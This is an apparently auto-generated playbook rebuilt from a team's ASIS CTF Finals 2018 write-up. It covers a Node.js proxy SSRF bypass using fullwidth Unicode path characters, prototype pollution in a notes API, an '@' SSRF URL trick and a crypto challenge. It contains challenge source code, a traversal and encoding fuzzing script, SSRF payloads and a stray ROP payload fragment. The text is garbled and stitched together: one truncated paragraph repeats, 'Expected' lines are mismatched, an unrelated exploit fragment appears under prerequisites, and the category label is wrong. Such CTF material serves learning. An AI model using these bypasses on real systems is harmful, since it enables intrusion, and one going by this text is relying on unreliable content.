# ASIS CTF Finals 2018

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A65B1C66A717F35E`
> Repository: balsn/ctf_writeup
> Original path: 20181124-asisctffinal/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20181124-asisctffinal/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `hash_cracking`
**Platform:** 20181124 Asisctffinal
**Difficulty:** 

## Description

bookgin First the server gives the link to proxy/internal_website/public_notes and proxy/internal_website/public_links in the landing page. I try to use different API endpoint like proxy/internal_website/aaaa, and the server returns all the availble API for me: Let's check out source_code of the server: The server basically behaves like a reverse proxy. Excluding /proxy/interal_website, all the other APIs require the connection from localhost. The main objective is visiting /flag/:token via /proxy/internal_website/:page but we have to find an approach to bypass the following constraints: 1. :page doesn't contain flag 2. :page starts with public_notes, public_links or source_code 3. cannot co

## Concept

bookgin First the server gives the link to proxy/internal_website/public_notes and proxy/internal_website/public_links in the landing page. I try to use different API endpoint like proxy/internal_website/aaaa, and the server returns all the availble API for me: Let's check out source_code of the server: The server basically behaves like a reverse proxy. Excluding /proxy/interal_website, all the other APIs require the connection from localhost. The main objective is visiting /flag/:token via /proxy/internal_website/:page but we have to find an approach to bypass the following constraints: 1. :page doesn't contain flag 2. :page starts with public_notes, public_links or source_code 3. cannot co

## Objective

Reproduce the documented solution for ASIS CTF Finals 2018 and recover the flag.

## Prerequisites

- if len(sys.argv) < 2: this would work in the origin remote server fd = 6 else: or enter a file descriptor, probably 6 to 10, here may require some brute force fd = int(sys.argv[1]) time.sleep(1) payload = '<REDACTED_FLAG>\x00'.ljust(0x20, 'a') payload += flat([buf-0x400, pop_rdi, 0, pop_rsi_r15, buf-0x400, 0, pop_rdx, 0x400, read_plt, pop_rdi, fd, pop_rsi_r15, buf-0x400, 0, pop_rdx, 0x400,

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Proxy-Proxy
- Proxy-Proxy (command 2)
- Proxy-Proxy (command 3)
- Failed attempts

## Tools

curl, netcat, python, pwntools, strings, file, binwalk, strace

## Phases

### analysis: Proxy-Proxy

bookgin First the server gives the link to proxy/internal_website/public_notes and proxy/internal_website/public_links in the landing page. I try to use different API endpoint like proxy/internal_website/aaaa, and the server returns all the availble API for me: Let's check out source_code of the server: The server basically behaves like a reverse proxy. Excluding /proxy/interal_website, all the other APIs require the connection from localhost. The main objective is visiting /flag/:token via /pro

```javascript
available_endpoints = ['public_notes', 'public_links', 'source_code']
```

**Expected:** returns all the availble API for me: Let's check out source_code of the server: The server basically behaves like a reverse proxy.

### analysis: Proxy-Proxy (command 2)

bookgin First the server gives the link to proxy/internal_website/public_notes and proxy/internal_website/public_links in the landing page. I try to use different API endpoint like proxy/internal_website/aaaa, and the server returns all the availble API for me: Let's check out source_code of the server: The server basically behaves like a reverse proxy. Excluding /proxy/interal_website, all the other APIs require the connection from localhost. The main objective is visiting /flag/:token via /pro

```javascript
const express = require('express');
const fs = require('fs');
const path = require('path');
const body_parser = require('body-parser');
const md5 = require('md5');
const http = require('http');
var ip = require("ip");
require('x-date');

var server_ip = ip.address()

const server = express();
server.use(body_parser.urlencoded({
    extended: true
}));

server.use(express.static('public'))
server.set('views', path.join(__dirname, 'views'));
server.set('view engine', 'jade');
server.listen(5000)

server.get('/', function (request, result) {
    result.render('index');
    result.end()
})

function check_endpoint(available_endpoints, endpoint) {
    for (i of available_endpoints) {
        if (endpoint.indexOf(i) == 0) {
            return true;
        }
    }
    return false;
}

fs.readFile('flag.dat', 'utf8', function (err, contents) {
    if (err) {
        throw err;
    }
    flag = contents;
})

server.get('/proxy/internal_website/:page', function (request, result) {

    var available_endpoints = ['public_notes', 'public_links', 'source_code']
    var page = request.params.page

    result.setHeader('X-Node-js-Version', 'v8.12.0')
    result.setHeader('X-Express-Version', 'v4.16.3')

    if (page.toLowerCase().includes('flag')) {
        result.sendStatus(403)
        result.end()
    } else if (!check_endpoint(available_endpoints, page)) {
        result.render('available_endpoints', { endpoints: JSON.stringify(available_endpoints) })
        result.end()
    } else {
        http.get('http://127.0.0.1:5000/' + page, function (res) {

            res.setEncoding('utf8');
            if (res.statusCode == 200) {
                res.on('data', function (chunk) {
                    result.render('proxy', { contents: chunk })
                    result.end()
                });
            } else if (res.statusCode == 404) {
                result.render('proxy', { contents: 'The resource not found.' })
                result.end()
            } else {
                result.end()
            }
        }).on('error', function (e) {
            console.log("Got error: " + e.message);
        });
    }
})

server.use(function (request, result, next) {
    ip = request.connection.remoteAddress
    if (ip.substr(0, 7) == "::ffff:") {
        ip = ip.substr(7)
    }

    if (ip != '127.0.0.1' && ip != server_ip) {
        result.render('unauthorized')
        result.end()
    } else {
        next()
    }
})

server.get('/public_notes', function (request, result) {
    result.render('public_notes');
    result.end()
})

server.get('/public_links', function (request, result) {
    result.render('public_links');
    result.end()
})

server.get('/source_code', function (request, result) {
    fs.readFile('server.js', 'utf8', function (err, contents) {
        if (err) {
            throw err;
        }
        result.render('source_code', { source: contents })
        result.end()
    })
})

server.get('/flag/:token', function (request, result) {
    var token = <REDACTED_SECRET>
    if (token.length > 10) {
		console.log(ip)
        fs.writeFile('public/temp/' + md5(ip + token), flag, (err) => {
            if (err) throw err;
            result.end();
        });
    }
})

server.get('/', function (request, result) {
    result.render('index');
    result.end()
})

server.get('*', function (req, result) {
    result.sendStatus(404);
    result.end()
});
```

**Expected:** returns all the availble API for me: Let's check out source_code of the server: The server basically behaves like a reverse proxy.

### analysis: Proxy-Proxy (command 3)

bookgin First the server gives the link to proxy/internal_website/public_notes and proxy/internal_website/public_links in the landing page. I try to use different API endpoint like proxy/internal_website/aaaa, and the server returns all the availble API for me: Let's check out source_code of the server: The server basically behaves like a reverse proxy. Excluding /proxy/interal_website, all the other APIs require the connection from localhost. The main objective is visiting /flag/:token via /pro

Documented artifact:
http.get('http://localhost:1234/\uff2e\uff2e')

GET /.. HTTP/1.1
Host: localhost:1234
Connection: close

**Expected:** returns all the availble API for me: Let's check out source_code of the server: The server basically behaves like a reverse proxy.

### analysis: Failed attempts

Using ../ to bypass the constaint 2 in node http module Actually node v11.0.0 supports this feature. We can pass the /aaaaa/../flag to the parameter, the node http will resolve to /flag and send the request to /flag. However this doesn't work in node v8.12.0. Using ../ or percent encoding to bypass the constaint2 in express router However express seems to parse the API very strictly...... I can't even make the express parsing incorrectly ../ only works in static filepath, like images/../images/i

```javascript
const http = require('http');

function get(url) {
  return new Promise(resolve => {
    //console.log(JSON.stringify(url))
    try {
        http.get(url,r => {
        r.setEncoding('utf8');
        r.on('data', c => {
        if (c.indexOf('index') != -1 && r.statusCode == 200)
          resolve(console.log(url, c))
        if (c.indexOf('public_links') != -1 && r.statusCode == 200)
          resolve(console.log(url, c))
        else
          resolve();
      });
    }).on('error', e => resolve());
    } catch(e) {
      resolve();
    }
  });
}

var seeds = ['', '//', '\uff2f\uff2f', '\uff2e\uff2e', '%2f', '..', '..\\..\\', '..\\', '../', '\\\\', 'public_links', '/', '%2e%2e', '%252e%252e', '..', '.', '?', '%2f', '%252f', '%3f', '%253f', '\\\\', '\\', '%5c', '%255c', '\x00', '\x01', '\x02', '\x03', '\x04', '\x05', '\x06', '\x07', '\x08', '\t', '\n', '\x0b', '\x0c', '\r', '\x0e', '\x0f', '\x10', '\x11', '\x12', '\x13', '\x14', '\x15', '\x16', '\x17', '\x18', '\x19', '\x1a', '\x1b', '\x1c', '\x1d', '\x1e', '\x1f', ' ', '!', '"', '#', '$', '%', '&', "'", '(', ')', '*', '+', ',', '-', '.', '/', ':', ';', '', '?', '@', '[', '\\', ']', '^', '_', '`', '{', '|', '}', '~', '\x7f']

;
(async () => {
  for (let i of seeds)
  for (let j of seeds)
  for (let k of seeds){
    url = 'http://127.0.0.1:5000/public_notes' + i+j+k
    await get(url)
  }
})()
```

### analysis: Secure API

bookgin We are given a nodejs API which we can read/write the notes. Follow the instruction on the landing page and visit /help, and we can see a hidden file fetcher API: The main script includes other routers in ./api/routes/routes. However, most of the note API is not interesting because the read-only in config.json is set to true. We cannot create/delete a new note. Here is the note router source code: In other APIs, the most suspicious one is status: It will execute those innocuous shell com

Documented artifact:
{
  "API":"JS Fetcher, ver Beta","endpoints": [{
      "endpoint":"/fetchJSAPI/fetch",
      "method":"GET",
      "description":"Fetch a JS file and show it.",
      "params":{"path":"The file path"}
    }]
}

### analysis: Secure API (command 2)

bookgin We are given a nodejs API which we can read/write the notes. Follow the instruction on the landing page and visit /help, and we can see a hidden file fetcher API: The main script includes other routers in ./api/routes/routes. However, most of the note API is not interesting because the read-only in config.json is set to true. We cannot create/delete a new note. Here is the note router source code: In other APIs, the most suspicious one is status: It will execute those innocuous shell com

```javascript
const express = require('express');
const path = require('path');
const body_parser = require('body-parser');
const FileSync = require('lowdb/adapters/FileSync')
const lowdb = require('lowdb');

const adapter = new FileSync('db.json')
const db = lowdb(adapter)

const server = express();
server.use(express.static('public'))
server.set('views', path.join(__dirname, 'views'));
server.set('view engine', 'jade');
server.listen(4000)

server.use(body_parser.json({ type: 'application/*+json' }))
server.use(body_parser.urlencoded({ extended: true }));

var routes = require('./api/routes/routes');
routes(server);

server.get('*', function (req, result) {
    result.sendStatus(404);
    result.end()
});
```

### analysis: Secure API (command 3)

bookgin We are given a nodejs API which we can read/write the notes. Follow the instruction on the landing page and visit /help, and we can see a hidden file fetcher API: The main script includes other routers in ./api/routes/routes. However, most of the note API is not interesting because the read-only in config.json is set to true. We cannot create/delete a new note. Here is the note router source code: In other APIs, the most suspicious one is status: It will execute those innocuous shell com

```javascript
'use strict';
const fs = require('fs');
const path = require('path')
const uuid = require('uuid');
const _ = require('lodash');
var notes_model = require('../models/notes_model');
const config = JSON.parse(fs.readFileSync(path.join(__dirname, '../../config.json')))

var utilities = require('../controllers/utilities');

exports.fetch_all_notes = function (req, res) {
    res.json(notes_model.notes.value());
    res.end()
};

exports.fetch_a_note = function (req, res) {
    var data = notes_model.notes_data.find({ "id": req.params.noteId, "key": req.params.noteKey }).value(data)

    if (typeof data === 'undefined') {
        res.json(utilities.send_result(false, "Either invalid node-data.id or node-data.key has been submitted."));
        res.end()
    } else {
        res.json(utilities.send_result(true, "Authorization has been granted. The note has been fetched from database.", data));
        res.end()
    }
};

exports.delete_a_note = function (req, res) {
    if (!config.read_only) {

        var data = notes_model.notes_data.remove({ "id": req.params.noteId, "key": req.params.noteKey }).write()

        if (!Object.keys(data).length) {
            res.json(utilities.send_result(false, "Either invalid node-data.id or node-data.key has been submitted."));
            res.end()
        } else {
            notes_model.notes.remove({ "id": req.params.noteId }).write()
            res.json(utilities.send_result(true, "Authorization has been granted. The note has been deleted.", { "data": data[0].id }));
            res.end()
        }
    }else{
        res.json(utilities.send_result(false, "This section is inactive duo to read-only mode.",{}));
    }
};

exports.make_a_note = function (req, res) {

    if ('notedata' in req.body && '0' in req.body.notedata) {
        var data_to_insert = req.body.notedata[0]
        if (!('owner' in data_to_insert) || !('description' in data_to_insert) || !('key' in data_to_insert) || !('note' in data_to_insert)) {
            var data_to_insert = _.merge({ "owner": "BLANK", "description": "BLANK", "key": "BLANK", "note": "BLANK" }, data_to_insert)
        }

        var id = uuid()
        var notes_data_1 = { "id": id, "owner": data_to_insert.owner, "description": data_to_insert.description }
        var notes_data_2 = { "id": id, "key": data_to_insert.key, "note": data_to_insert.note }

        if (!config.read_only) {

            notes_model.notes.push(notes_data1).write()
            notes_model.notes_data.push(notes_data2).write()

            res.json(utilities.send_result(true, "The note has been created.", { "public": notes_data_1, "secret": notes_data_2 }));
        } else {
            res.json(utilities.send_result(false, "The note has not been created duo to read-only mode.", { "public": notes_data_1, "secret": notes_data_2 }));
        }
    } else {
        res.end()
    }
};
```

### analysis: Falled Attempts

Trying to bypass the endswith .js check: Although I can use percent-encoding %2f to send /, I can't bypass the file extension check. Actually I don't have other failled attempts. If you cannot come out of Prototype pollution, don't be disappointed. At least you learn something new :)

```javascript
exports.fetch = function (req, res) {
    var file_path = req.params.path
    var arr = file_path.split('.');

    if (arr.length > 1) {
        if (arr[arr.length - 1] == 'js') {
            fs.readFile(config.js_dir + file_path, { encoding: 'utf-8' }, function (err, data) {
                if (!err) {
                    res.writeHead(200, { 'Content-Type': 'text/html' });
                    res.write(data);
                    res.end();
                } else {
                    res.setHeader('JS-Files', 'test.js')
                    res.send(err)
                    res.end();
                }
            });
        } else {
            res.send('Only .js files.');
            res.end();
        }
    }else{
        res.send('Only .js files.');
        res.end();
    }
}
```

### analysis: SSL-VPN

bookgin Unsolved, for the compelte writeup please refer to @YShahinzadeh's writeup Basically this is a SSRF challenge, using @ to make the google.com part being interperted as HTTP Basic access authentication. I get the db.json through visiting http://{target_ip}:8000/db.json/. Just append a slash. It's silly I didn't solve this one, because I forget to try the empty string in the path parameter...... so I assume it must be /.

**Expected:** http://google.com@127.0.0.1:12345/abc

//send the request to 127.0.0.1:12345

### analysis: Made by baby

FWEASD We are provided with an encrypted png and an encrypt script. Here is the encrypt function from secret import exp, key def encrypt(exp, num, key): assert key >> 512 <= 1 num = num + key msg = bin(num)[2:][::-1] C, i = 0, 1 for b in msg: C += int(b) * (expi + (-1)i) i += 1 try: enc = hex(C)[2:].rstrip('L').decode('hex') except: enc = ('0' + hex(C)[2:].rstrip('L')).decode('hex') return enc flag = open('flag.png', 'r').read() msg = int(flag.encode('hex'), 16) enc = encrypt(exp, msg, key) f =

Documented artifact:
We can see that this function simply convert base-10 system to base-2 system, then interpret it as it is base-`exp` system, however, there are some more operation.
1. add `num`, which is `flag.png`, with a small number, `key`.
2. multiply `num` by `exp`, since in `encrypt()`, `i` start with 1.
3. add some small noise while interpreting base-2 system as it is base-`exp` system. 

So we can expect that, if we find the correct `exp`, and convert it to base-`exp` system, besides some low bits, most bits should 0 or 1.

We first bruteforce to find that `exp` may be 3. Then ignore the noise added and recover it with the following script.

**Expected:** return enc flag = open('flag.

## Failed Approaches / Negative Results

- Using ../ to bypass the constaint 2 in node http module
- Actually node v11.0.0 supports this feature. We can pass the /aaaaa/../flag to the parameter, the node http will resolve to /flag and send the request to /flag. However this doesn't work in node v8.12.0.
- Using ../ or percent encoding to bypass the constaint2 in express router
- However express seems to parse the API very strictly...... I can't even make the express parsing incorrectly
- ../ only works in static filepath, like images/../images/image.png.
- Write a fuzzing script to find characters which make the parser parsing incorrectly:

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20181124-asisctffinal/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20181124-asisctffinal/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
